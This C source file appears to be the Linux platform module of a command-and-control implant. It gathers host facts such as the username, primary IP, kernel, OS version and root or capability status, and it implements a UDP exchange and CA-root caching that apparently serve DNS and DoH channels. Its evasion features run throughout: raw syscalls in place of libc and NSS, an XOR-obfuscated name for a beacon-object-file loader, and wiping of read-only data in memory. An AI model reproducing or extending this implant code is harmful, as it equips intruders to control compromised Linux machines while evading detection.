/*
 * os.c — Linux implementation of the c2_platform contract.
 *
 * Host facts, filesystem metadata, random bytes, time and process identity use
 * the direct kernel entry wrappers in platform/linux/syscall.h instead of libc
 * helpers. Username and IP enumeration avoid NSS and getifaddrs: /etc/passwd
 * is parsed directly and addresses come from a netlink route dump. The
 * dependency resolver and in-memory ELF loader live in libload.c/elfload.c.
 */

#define _GNU_SOURCE

#include "platform.h"

#include "obf.h"
#include "platform/linux/parsers.h"
#include "platform/linux/syscall.h"

#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/capability.h>
#include <linux/if_addr.h>
#include <linux/if_link.h>
#include <linux/netlink.h>
#include <linux/rtnetlink.h>
#include <linux/types.h>
#include <net/if.h>
#include <netdb.h>
#include <netinet/in.h>
#include <poll.h>
#include <stdatomic.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/time.h>
#include <sys/utsname.h>
#include <time.h>
#include <unistd.h>

#ifndef AT_FDCWD
#define AT_FDCWD -100
#endif
#ifndef AT_SYMLINK_NOFOLLOW
#define AT_SYMLINK_NOFOLLOW 0x100
#endif

const char *c2_platform_goos(void) {
  return "linux";
}

const char *c2_platform_goarch(void) {
#if defined(__x86_64__)
  return "amd64";
#elif defined(__i386__)
  return "386";
#elif defined(__aarch64__)
  return "arm64";
#elif defined(__arm__)
  return "arm";
#elif defined(__riscv) && (__riscv_xlen == 64)
  return "riscv64";
#else
  return "unknown";
#endif
}

const char *c2_platform_module_ext(void) {
  return "so";
}

size_t c2_platform_bof_dependency(char *out, size_t cap) {
  /* "coffloader_linux", XORed with C2_OBF_KEY. */
  static const uint8_t name[] = {0x39, 0x35, 0x3c, 0x3c, 0x36, 0x35,
                                 0x3b, 0x3e, 0x3f, 0x28, 0x05, 0x36,
                                 0x33, 0x34, 0x2f, 0x22};
  return c2_obf_decode(name, sizeof(name), out, cap);
}

/* Read up to cap-1 bytes of a host file with direct syscalls. Succeeds with
 * a bounded prefix if the file exceeds cap-1 bytes. */
static int read_file_bounded(const char *path, char *out, size_t cap,
                             size_t *out_len) {
  if (path == NULL || out == NULL || cap == 0)
    return -1;
  long fd = c2_linux_openat(AT_FDCWD, path, O_RDONLY | O_CLOEXEC, 0);
  if (fd < 0)
    return -1;
  size_t off = 0;
  int err = 0;
  while (off + 1 < cap) {
    long n = c2_linux_read((int)fd, out + off, cap - 1 - off);
    if (n == -EINTR)
      continue;
    if (n < 0) {
      err = 1;
      break;
    }
    if (n == 0)
      break;
    off += (size_t)n;
  }
  (void)c2_linux_close((int)fd);
  out[off] = '\0';
  if (out_len != NULL)
    *out_len = off;
  return err ? -1 : 0;
}

int c2_platform_username(char *out, size_t cap) {
  if (out == NULL || cap == 0)
    return -1;
  uint32_t uid = (uint32_t)c2_linux_getuid();
  long fd = c2_linux_openat(AT_FDCWD, "/etc/passwd", O_RDONLY | O_CLOEXEC, 0);
  if (fd < 0) {
    out[0] = '\0';
    return -1;
  }
  /* Stream /etc/passwd line-by-line so arbitrarily large account tables still
   * resolve without loading the whole file into memory. */
  char chunk[4096];
  char line[1024];
  size_t line_len = 0;
  int drop_line = 0;
  int rc = -1;
  for (;;) {
    long n = c2_linux_read((int)fd, chunk, sizeof(chunk));
    if (n == -EINTR)
      continue;
    if (n <= 0)
      break;
    for (size_t i = 0; i < (size_t)n; i++) {
      char c = chunk[i];
      if (c == '\n') {
        if (!drop_line && line_len > 0 &&
            c2_linux_passwd_lookup_uid(line, line_len, uid, out, cap) == 0) {
          rc = 0;
          break;
        }
        line_len = 0;
        drop_line = 0;
      } else if (!drop_line) {
        if (line_len < sizeof(line))
          line[line_len++] = c;
        else
          drop_line = 1;
      }
    }
    if (rc == 0)
      break;
  }
  if (rc != 0 && !drop_line && line_len > 0)
    rc = c2_linux_passwd_lookup_uid(line, line_len, uid, out, cap);
  (void)c2_linux_close((int)fd);
  if (rc != 0) {
    out[0] = '\0';
    return -1;
  }
  return 0;
}

void c2_platform_process_facts(c2_process_facts *out) {
  if (out == NULL)
    return;
  memset(out, 0, sizeof(*out));
  out->has_pid = 1;
  out->pid = (int64_t)c2_linux_getpid();
  out->has_ppid = 1;
  out->ppid = (int64_t)c2_linux_getppid();

  size_t n = 0;
  if (read_file_bounded("/proc/self/cmdline", out->cmdline,
                        sizeof(out->cmdline), &n) == 0 &&
      n > 0) {
    n = c2_linux_cmdline_flatten(out->cmdline, n);
    out->cmdline[n] = '\0';
  }
  if (out->cmdline[0] == '\0') {
    size_t cn = 0;
    if (read_file_bounded("/proc/self/comm", out->cmdline, sizeof(out->cmdline),
                          &cn) == 0 &&
        cn > 0) {
      while (cn > 0 &&
             (out->cmdline[cn - 1] == '\n' || out->cmdline[cn - 1] == '\r'))
        cn--;
      out->cmdline[cn] = '\0';
    }
  }
}

/* ------------------------------------------------------------------------- */
/* Netlink: primary IPv4 address without getifaddrs or NSS                    */
/* ------------------------------------------------------------------------- */

static int nl_open_route(uint32_t *seq_out) {
  long fd = c2_linux_socket(AF_NETLINK, SOCK_RAW | SOCK_CLOEXEC, NETLINK_ROUTE);
  if (fd < 0)
    return -1;
  struct sockaddr_nl local;
  memset(&local, 0, sizeof(local));
  local.nl_family = AF_NETLINK;
  if (c2_linux_bind((int)fd, &local, (unsigned int)sizeof(local)) < 0) {
    (void)c2_linux_close((int)fd);
    return -1;
  }
  struct timeval tv = {.tv_sec = 2, .tv_usec = 0};
  (void)c2_linux_setsockopt((int)fd, SOL_SOCKET, SO_RCVTIMEO, &tv,
                            (unsigned int)sizeof(tv));
  *seq_out = 0;
  return (int)fd;
}

static int nl_send(int fd, uint16_t type, uint16_t flags, uint32_t seq,
                   const void *payload, size_t payload_len) {
  uint8_t msg[128];
  if (sizeof(struct nlmsghdr) + payload_len > sizeof(msg))
    return -1;
  memset(msg, 0, sizeof(msg));
  struct nlmsghdr *nh = (struct nlmsghdr *)msg;
  nh->nlmsg_len = (uint32_t)(sizeof(*nh) + payload_len);
  nh->nlmsg_type = type;
  nh->nlmsg_flags = flags;
  nh->nlmsg_seq = seq;
  nh->nlmsg_pid = 0;
  if (payload_len > 0)
    memcpy(msg + sizeof(*nh), payload, payload_len);
  struct sockaddr_nl kernel;
  memset(&kernel, 0, sizeof(kernel));
  kernel.nl_family = AF_NETLINK;
  long rc = c2_linux_sendto(fd, msg, nh->nlmsg_len, 0, &kernel,
                            (unsigned int)sizeof(kernel));
  return rc == (long)nh->nlmsg_len ? 0 : -1;
}

/*
 * Read one netlink dump into `buf` until NLMSG_DONE or NLMSG_ERROR for `seq`.
 * Always drains the multipart response so a subsequent dump on the same socket
 * never reads stale frames, even when the reply exceeds `cap`.
 */
static ssize_t nl_dump(int fd, uint16_t type, uint32_t seq, uint8_t *buf,
                       size_t cap) {
  struct ifinfomsg ifi;
  struct ifaddrmsg ifa;
  const void *payload = &ifa;
  size_t payload_len = sizeof(ifa);
  memset(&ifa, 0, sizeof(ifa));
  ifa.ifa_family = AF_UNSPEC;
  if (type == RTM_GETLINK) {
    memset(&ifi, 0, sizeof(ifi));
    ifi.ifi_family = AF_UNSPEC;
    payload = &ifi;
    payload_len = sizeof(ifi);
  }
  if (nl_send(fd, type, NLM_F_REQUEST | NLM_F_DUMP, seq, payload,
              payload_len) != 0)
    return -1;
  uint8_t pkt[8192];
  size_t off = 0;
  for (;;) {
    long n = c2_linux_recvfrom(fd, pkt, sizeof(pkt), 0, NULL, NULL);
    if (n == -EINTR)
      continue;
    if (n <= 0)
      return off > 0 ? (ssize_t)off : -1;
    size_t scan = 0;
    int done = 0;
    while (scan + sizeof(struct nlmsghdr) <= (size_t)n) {
      struct nlmsghdr nh;
      memcpy(&nh, pkt + scan, sizeof(nh));
      if (nh.nlmsg_len < sizeof(nh) || nh.nlmsg_len > (size_t)n - scan)
        break;
      size_t aligned =
          (nh.nlmsg_len + NLMSG_ALIGNTO - 1) & ~(size_t)(NLMSG_ALIGNTO - 1);
      if (aligned == 0)
        break;
      size_t step = aligned <= (size_t)n - scan ? aligned : nh.nlmsg_len;
      if (nh.nlmsg_seq == seq) {
        if (nh.nlmsg_type == NLMSG_DONE || nh.nlmsg_type == NLMSG_ERROR) {
          done = 1;
          break;
        }
        if (aligned <= cap - off) {
          memcpy(buf + off, pkt + scan, nh.nlmsg_len);
          if (aligned > nh.nlmsg_len)
            memset(buf + off + nh.nlmsg_len, 0, aligned - nh.nlmsg_len);
          off += aligned;
        }
      }
      scan += step;
    }
    if (done)
      return (ssize_t)off;
  }
}

static int link_usable(const c2_linux_iflink *links, size_t n,
                       uint32_t ifindex) {
  for (size_t i = 0; i < n; i++) {
    if (links[i].ifindex != ifindex)
      continue;
    if ((links[i].flags & IFF_UP) == 0)
      return 0;
    if ((links[i].flags & IFF_LOOPBACK) != 0)
      return 0;
    return 1;
  }
  return 1; /* no link record: accept a non-loopback address */
}

int c2_platform_primary_ip(char *out, size_t cap) {
  if (out == NULL || cap == 0)
    return -1;
  uint32_t seq = 0;
  int fd = nl_open_route(&seq);
  if (fd < 0)
    return -1;
  size_t max_buf = 64u * 1024u;
  uint8_t *buf = (uint8_t *)malloc(max_buf);
  if (buf == NULL) {
    (void)c2_linux_close(fd);
    return -1;
  }
  int rc = -1;
  ssize_t llen = nl_dump(fd, RTM_GETLINK, ++seq, buf, max_buf);
  c2_linux_iflink links[64];
  size_t nlinks = 0;
  if (llen > 0)
    nlinks = c2_linux_netlink_parse_links(buf, (size_t)llen, links,
                                          sizeof(links) / sizeof(links[0]));
  ssize_t alen = nl_dump(fd, RTM_GETADDR, ++seq, buf, max_buf);
  c2_linux_ipv4 addrs[C2_LINUX_NETLINK_ADDR_MAX];
  size_t naddrs = 0;
  if (alen > 0)
    naddrs = c2_linux_netlink_parse_addrs(buf, (size_t)alen, addrs,
                                          sizeof(addrs) / sizeof(addrs[0]));
  for (size_t i = 0; i < naddrs; i++) {
    if (addrs[i].addr[0] == 127 || addrs[i].addr[0] == 0)
      continue;
    if (!link_usable(links, nlinks, addrs[i].ifindex))
      continue;
    int n = snprintf(out, cap, "%u.%u.%u.%u", (unsigned)addrs[i].addr[0],
                     (unsigned)addrs[i].addr[1], (unsigned)addrs[i].addr[2],
                     (unsigned)addrs[i].addr[3]);
    if (n > 0 && (size_t)n < cap) {
      rc = 0;
      break;
    }
  }
  free(buf);
  (void)c2_linux_close(fd);
  return rc;
}

int c2_platform_kernel(char *out, size_t cap) {
  if (out == NULL || cap == 0)
    return -1;
  struct utsname u;
  if (c2_linux_uname(&u) != 0)
    return -1;
  snprintf(out, cap, "%s", u.release);
  return 0;
}

int c2_platform_os_version(char *out, size_t cap) {
  if (out == NULL || cap == 0)
    return -1;
  const size_t buf_cap = 16u * 1024u;
  char *buf = (char *)malloc(buf_cap);
  if (buf != NULL) {
    size_t n = 0;
    if (read_file_bounded("/etc/os-release", buf, buf_cap, &n) == 0 &&
        c2_linux_os_release_pretty(buf, n, out, cap) == 0) {
      free(buf);
      return 0;
    }
    free(buf);
  }
  struct utsname u;
  if (c2_linux_uname(&u) != 0)
    return -1;
  snprintf(out, cap, "%s %s", u.sysname, u.release);
  return 0;
}

int c2_platform_is_elevated(void) {
  if (c2_linux_geteuid() == 0)
    return 1;
  struct __user_cap_header_struct hdr;
  struct __user_cap_data_struct data[2];
  memset(&hdr, 0, sizeof(hdr));
  memset(data, 0, sizeof(data));
  hdr.version = _LINUX_CAPABILITY_VERSION_3;
  if (c2_linux_capget(&hdr, data) != 0)
    return 0;
  uint32_t eff[2] = {data[0].effective, data[1].effective};
  return c2_linux_caps_elevated(eff);
}

int c2_platform_parse_ip(const char *host, c2_host_addr *out) {
  if (host == NULL || host[0] == '\0' || out == NULL)
    return -1;
  memset(out, 0, sizeof(*out));
  struct in_addr a4;
  if (inet_pton(AF_INET, host, &a4) == 1) {
    out->family = C2_HOST_FAMILY_V4;
    memcpy(out->addr, &a4, 4);
    return 0;
  }
  struct in6_addr a6;
  if (inet_pton(AF_INET6, host, &a6) == 1) {
    out->family = C2_HOST_FAMILY_V6;
    memcpy(out->addr, &a6, 16);
    return 0;
  }
  return -1;
}

static int host_addr_seen(const c2_host_addr *addrs, size_t count,
                          const c2_host_addr *candidate) {
  for (size_t i = 0; i < count; i++) {
    if (addrs[i].family == candidate->family &&
        addrs[i].scope_id == candidate->scope_id &&
        memcmp(addrs[i].addr, candidate->addr,
               candidate->family == C2_HOST_FAMILY_V4 ? 4 : 16) == 0)
      return 1;
  }
  return 0;
}

int c2_platform_resolve_host(const char *host, c2_host_addr *out, size_t max,
                             size_t *count) {
  if (count != NULL)
    *count = 0;
  if (host == NULL || host[0] == '\0' || out == NULL || max == 0)
    return -1;
  c2_host_addr numeric;
  if (c2_platform_parse_ip(host, &numeric) == 0) {
    out[0] = numeric;
    if (count != NULL)
      *count = 1;
    return 0;
  }
  struct addrinfo hints;
  memset(&hints, 0, sizeof(hints));
  hints.ai_family = AF_UNSPEC;
  hints.ai_socktype = SOCK_STREAM;
  struct addrinfo *res = NULL;
  if (getaddrinfo(host, NULL, &hints, &res) != 0 || res == NULL)
    return -1;
  size_t n = 0;
  for (struct addrinfo *ai = res; ai != NULL && n < max; ai = ai->ai_next) {
    c2_host_addr a;
    memset(&a, 0, sizeof(a));
    if (ai->ai_family == AF_INET &&
        ai->ai_addrlen >= sizeof(struct sockaddr_in)) {
      const struct sockaddr_in *sin = (const struct sockaddr_in *)ai->ai_addr;
      a.family = C2_HOST_FAMILY_V4;
      memcpy(a.addr, &sin->sin_addr, 4);
    } else if (ai->ai_family == AF_INET6 &&
               ai->ai_addrlen >= sizeof(struct sockaddr_in6)) {
      const struct sockaddr_in6 *sin6 =
          (const struct sockaddr_in6 *)ai->ai_addr;
      a.family = C2_HOST_FAMILY_V6;
      memcpy(a.addr, &sin6->sin6_addr, 16);
      a.scope_id = (uint32_t)sin6->sin6_scope_id;
    } else {
      continue;
    }
    if (!host_addr_seen(out, n, &a))
      out[n++] = a;
  }
  freeaddrinfo(res);
  if (count != NULL)
    *count = n;
  return n > 0 ? 0 : -1;
}

static int parse_port_number(const char *port, uint16_t *out) {
  if (port == NULL || port[0] == '\0' || out == NULL)
    return -1;
  uint32_t value = 0;
  for (const char *p = port; *p != '\0'; p++) {
    if (*p < '0' || *p > '9')
      return -1;
    value = value * 10u + (uint32_t)(*p - '0');
    if (value > 65535u)
      return -1;
  }
  if (value == 0)
    return -1;
  *out = (uint16_t)value;
  return 0;
}

int c2_platform_udp_exchange(const char *host, const char *port,
                             const uint8_t *query, size_t query_len,
                             uint8_t *reply, size_t reply_cap,
                             size_t *reply_len, uint32_t timeout_ms) {
  if (reply_len != NULL)
    *reply_len = 0;
  if (host == NULL || port == NULL || query == NULL || reply == NULL ||
      reply_cap == 0 || query_len < 2)
    return -1;
  uint16_t port_number = 0;
  if (parse_port_number(port, &port_number) != 0)
    return -1;
  c2_host_addr addrs[C2_HOST_ADDR_MAX];
  size_t count = 0;
  if (c2_platform_resolve_host(host, addrs, C2_HOST_ADDR_MAX, &count) != 0 ||
      count == 0)
    return -1;
  if (timeout_ms == 0)
    timeout_ms = 10000;
  if (timeout_ms > 60000)
    timeout_ms = 60000;

  for (size_t i = 0; i < count; i++) {
    int family = addrs[i].family == C2_HOST_FAMILY_V4 ? AF_INET : AF_INET6;
    long fd = c2_linux_socket(family, SOCK_DGRAM, IPPROTO_UDP);
    if (fd < 0)
      continue;
    struct sockaddr_in sin;
    struct sockaddr_in6 sin6;
    const struct sockaddr *sa = NULL;
    socklen_t salen = 0;
    if (family == AF_INET) {
      memset(&sin, 0, sizeof(sin));
      sin.sin_family = AF_INET;
      sin.sin_port = htons(port_number);
      memcpy(&sin.sin_addr, addrs[i].addr, 4);
      sa = (const struct sockaddr *)&sin;
      salen = sizeof(sin);
    } else {
      memset(&sin6, 0, sizeof(sin6));
      sin6.sin6_family = AF_INET6;
      sin6.sin6_port = htons(port_number);
      memcpy(&sin6.sin6_addr, addrs[i].addr, 16);
      sin6.sin6_scope_id = addrs[i].scope_id;
      sa = (const struct sockaddr *)&sin6;
      salen = sizeof(sin6);
    }
    if (c2_linux_connect((int)fd, sa, (unsigned int)salen) != 0) {
      (void)c2_linux_close((int)fd);
      continue;
    }
    long sent = c2_linux_sendto((int)fd, query, query_len, 0, NULL, 0);
    if (sent != (long)query_len) {
      (void)c2_linux_close((int)fd);
      continue;
    }
    uint64_t deadline = c2_platform_monotonic_ms() + timeout_ms;
    for (;;) {
      uint64_t now = c2_platform_monotonic_ms();
      if (now >= deadline)
        break;
      struct pollfd pfd;
      memset(&pfd, 0, sizeof(pfd));
      pfd.fd = (int)fd;
      pfd.events = POLLIN;
      long wait = (long)(deadline - now);
      long prc;
      do {
        prc = c2_linux_poll(&pfd, 1, wait);
      } while (prc == -EINTR);
      if (prc <= 0)
        break;
      long n = c2_linux_recvfrom((int)fd, reply, reply_cap, MSG_DONTWAIT, NULL,
                                 NULL);
      if (n == -EINTR || n == -EAGAIN || n == -EWOULDBLOCK)
        continue;
      if (n < 12)
        break;
      if (reply[0] != query[0] || reply[1] != query[1])
        continue;
      if (reply_len != NULL)
        *reply_len = (size_t)n;
      (void)c2_linux_close((int)fd);
      return 0;
    }
    (void)c2_linux_close((int)fd);
  }
  return -1;
}

/* Re-reading the CA bundle for every DoH request is needless disk I/O. */
static uint8_t *g_roots_cache;
static size_t g_roots_cache_len;
static atomic_flag g_roots_cache_lock = ATOMIC_FLAG_INIT;

static void roots_lock(void) {
  while (atomic_flag_test_and_set_explicit(&g_roots_cache_lock,
                                           memory_order_acquire))
    ;
}

static void roots_unlock(void) {
  atomic_flag_clear_explicit(&g_roots_cache_lock, memory_order_release);
}

static int roots_return_copy(uint8_t **out, size_t *out_len) {
  uint8_t *copy = (uint8_t *)malloc(g_roots_cache_len + 1);
  if (copy == NULL)
    return -1;
  memcpy(copy, g_roots_cache, g_roots_cache_len);
  copy[g_roots_cache_len] = '\0';
  *out = copy;
  *out_len = g_roots_cache_len;
  return 0;
}

int c2_platform_system_roots_pem(uint8_t **out, size_t *out_len) {
  if (out == NULL || out_len == NULL)
    return -1;
  *out = NULL;
  *out_len = 0;
  roots_lock();
  if (g_roots_cache != NULL) {
    int rc = roots_return_copy(out, out_len);
    roots_unlock();
    return rc;
  }
  roots_unlock();

  static const char *const paths[] = {
      "/etc/ssl/certs/ca-certificates.crt",
      "/etc/pki/tls/certs/ca-bundle.crt",
      "/etc/ssl/cert.pem",
  };
  const size_t cap = 4u * 1024u * 1024u;
  for (size_t i = 0; i < sizeof(paths) / sizeof(paths[0]); i++) {
    char *buf = (char *)malloc(cap);
    if (buf == NULL)
      return -1;
    size_t len = 0;
    if (read_file_bounded(paths[i], buf, cap, &len) != 0 || len == 0) {
      free(buf);
      continue;
    }
    char *shrunk = (char *)realloc(buf, len + 1);
    if (shrunk != NULL)
      buf = shrunk;
    buf[len] = '\0';
    roots_lock();
    if (g_roots_cache == NULL) {
      g_roots_cache = (uint8_t *)buf;
      g_roots_cache_len = len;
      buf = NULL;
    }
    int rc = roots_return_copy(out, out_len);
    roots_unlock();
    free(buf);
    return rc;
  }
  return -1;
}

void c2_platform_sleep_ms(uint32_t ms) {
  struct c2_linux_timespec ts;
  ts.tv_sec = (long)(ms / 1000u);
  ts.tv_nsec = (long)(ms % 1000u) * 1000000L;
  while (c2_linux_nanosleep(&ts, &ts) == -EINTR)
    ;
}

uint64_t c2_platform_monotonic_ms(void) {
  struct c2_linux_timespec ts;
  memset(&ts, 0, sizeof(ts));
  if (c2_linux_clock_gettime(CLOCK_MONOTONIC, &ts) != 0)
    return 0;
  return (uint64_t)ts.tv_sec * 1000u + (uint64_t)ts.tv_nsec / 1000000u;
}

static int random_urandom(uint8_t *buf, size_t len) {
  long fd = c2_linux_openat(AT_FDCWD, "/dev/urandom", O_RDONLY | O_CLOEXEC, 0);
  if (fd < 0)
    return -1;
  size_t off = 0;
  while (off < len) {
    long n = c2_linux_read((int)fd, buf + off, len - off);
    if (n == -EINTR)
      continue;
    if (n <= 0)
      break;
    off += (size_t)n;
  }
  (void)c2_linux_close((int)fd);
  return off == len ? 0 : -1;
}

int c2_platform_random(uint8_t *buf, size_t len) {
  if (buf == NULL && len != 0)
    return -1;
  if (len == 0)
    return 0;
  size_t off = 0;
  while (off < len) {
    long n = c2_linux_getrandom(buf + off, len - off, 0);
    if (n > 0) {
      off += (size_t)n;
      continue;
    }
    if (n == -EINTR)
      continue;
    if (n == -ENOSYS)
      break;
    return -1;
  }
  if (off == len)
    return 0;
  return random_urandom(buf + off, len - off);
}

/* ------------------------------------------------------------------------- */
/* Filesystem                                                                */
/* ------------------------------------------------------------------------- */

static void statx_to_fs(const struct c2_linux_statx *sx, c2_fs_stat *out) {
  memset(out, 0, sizeof(*out));
  out->size = (uint64_t)sx->stx_size;
  out->mtime = (int64_t)sx->stx_mtime.tv_sec;
  out->mode = (uint32_t)sx->stx_mode;
  out->is_dir = S_ISDIR(sx->stx_mode);
  out->is_regular = S_ISREG(sx->stx_mode);
  out->is_symlink = S_ISLNK(sx->stx_mode);
}

static c2_status stat_path_direct(const char *path, int flags,
                                  c2_fs_stat *out) {
  struct c2_linux_statx sx;
  memset(&sx, 0, sizeof(sx));
  long rc = c2_linux_statx(AT_FDCWD, path, flags, C2_STATX_BASIC_STATS, &sx);
  if (rc == 0) {
    statx_to_fs(&sx, out);
    return C2_OK;
  }
  if (rc != -ENOSYS && rc != -EPERM)
    return C2_ERR_IO;
  /* Pre-statx kernels or seccomp filters that block statx with EPERM. */
  struct stat sb;
  if (stat(path, &sb) != 0)
    return C2_ERR_IO;
  memset(out, 0, sizeof(*out));
  out->size = (uint64_t)sb.st_size;
  out->mtime = (int64_t)sb.st_mtime;
  out->mode = (uint32_t)sb.st_mode;
  out->is_dir = S_ISDIR(sb.st_mode);
  out->is_regular = S_ISREG(sb.st_mode);
  out->is_symlink = S_ISLNK(sb.st_mode);
  return C2_OK;
}

c2_status c2_fs_stat_path(const char *path, c2_fs_stat *out) {
  if (path == NULL || out == NULL)
    return C2_ERR_ARG;
  return stat_path_direct(path, 0, out);
}

c2_status c2_fs_list_dir(const char *path, c2_dir_cb cb, void *ctx) {
  if (path == NULL || cb == NULL)
    return C2_ERR_ARG;
  long fd =
      c2_linux_openat(AT_FDCWD, path, O_RDONLY | O_DIRECTORY | O_CLOEXEC, 0);
  if (fd < 0)
    return C2_ERR_IO;
  c2_status st = C2_OK;
  uint8_t buf[8192];
  for (;;) {
    long n = c2_linux_getdents64((int)fd, buf, sizeof(buf));
    if (n == -EINTR)
      continue;
    if (n < 0) {
      st = C2_ERR_IO;
      break;
    }
    if (n == 0)
      break;
    size_t off = 0;
    int stop = 0;
    while (off + 19 <= (size_t)n) {
      uint16_t reclen = 0;
      memcpy(&reclen, buf + off + 16, sizeof(reclen));
      if (reclen < 19 || off + reclen > (size_t)n)
        break;
      const char *name = (const char *)(buf + off + 19);
      size_t max_name = (size_t)reclen - 19;
      size_t nlen = 0;
      while (nlen < max_name && name[nlen] != '\0')
        nlen++;
      if (nlen == max_name)
        break;
      if (!(nlen == 1 && name[0] == '.') &&
          !(nlen == 2 && name[0] == '.' && name[1] == '.')) {
        char full[C2_PATH_MAX];
        size_t plen = strlen(path);
        int w = snprintf(full, sizeof(full), "%s%s%s", path,
                         (plen > 0 && path[plen - 1] == '/') ? "" : "/", name);
        if (w > 0 && (size_t)w < sizeof(full)) {
          c2_fs_stat sb;
          if (c2_fs_stat_path(full, &sb) == C2_OK && cb(ctx, name, &sb) != 0) {
            stop = 1;
            break;
          }
        }
      }
      off += reclen;
    }
    if (stop)
      break;
  }
  (void)c2_linux_close((int)fd);
  return st;
}

c2_status c2_fs_cwd(char *out, size_t cap) {
  if (out == NULL || cap == 0)
    return C2_ERR_ARG;
  long rc = c2_linux_getcwd(out, cap);
  if (rc <= 0 || (size_t)rc > cap)
    return C2_ERR_IO;
  out[cap - 1] = '\0';
  return C2_OK;
}

c2_status c2_fs_chdir(const char *path) {
  if (path == NULL || path[0] == '\0')
    return C2_ERR_IO;
  return c2_linux_chdir(path) == 0 ? C2_OK : C2_ERR_IO;
}

static int make_dir(const char *path) {
  long rc = c2_linux_mkdirat(AT_FDCWD, path, 0700);
  if (rc == 0)
    return 0;
  if (rc == -EEXIST) {
    c2_fs_stat sb;
    return c2_fs_stat_path(path, &sb) == C2_OK && sb.is_dir ? 0 : -1;
  }
  return -1;
}

c2_status c2_fs_mkdir_p(const char *path) {
  if (path == NULL || path[0] == '\0')
    return C2_ERR_ARG;
  char tmp[C2_PATH_MAX];
  size_t len = strlen(path);
  if (len >= sizeof(tmp))
    return C2_ERR_ARG;
  memcpy(tmp, path, len + 1);

  for (char *p = tmp + 1; *p != '\0'; p++) {
    if (*p != '/')
      continue;
    *p = '\0';
    if (tmp[0] != '\0' && make_dir(tmp) != 0)
      return C2_ERR_IO;
    *p = '/';
  }
  size_t tail = strlen(tmp);
  if (tail > 1 && tmp[tail - 1] == '/')
    tmp[tail - 1] = '\0';
  if (make_dir(tmp) != 0)
    return C2_ERR_IO;
  return C2_OK;
}

c2_status c2_fs_format_time(int64_t mtime, char *out, size_t cap) {
  if (out == NULL || cap == 0)
    return C2_ERR_ARG;
  time_t t = (time_t)mtime;
  struct tm tm;
  if (localtime_r(&t, &tm) == NULL ||
      strftime(out, cap, "%Y-%m-%d %H:%M:%S", &tm) == 0) {
    snprintf(out, cap, "N/A");
    return C2_ERR_IO;
  }
  return C2_OK;
}

void c2_platform_wipe_rodata(void *ptr, size_t len) {
  if (ptr == NULL || len == 0)
    return;
  long page = sysconf(_SC_PAGESIZE);
  if (page <= 0)
    return;
  uintptr_t addr = (uintptr_t)ptr;
  uintptr_t start = addr & ~((uintptr_t)page - 1);
  uintptr_t end = (addr + len + (uintptr_t)page - 1) & ~((uintptr_t)page - 1);
  if (c2_linux_mprotect((void *)start, (size_t)(end - start),
                        PROT_READ | PROT_WRITE) != 0)
    return;
  memset(ptr, 0, len);
  (void)c2_linux_mprotect((void *)start, (size_t)(end - start), PROT_READ);
}
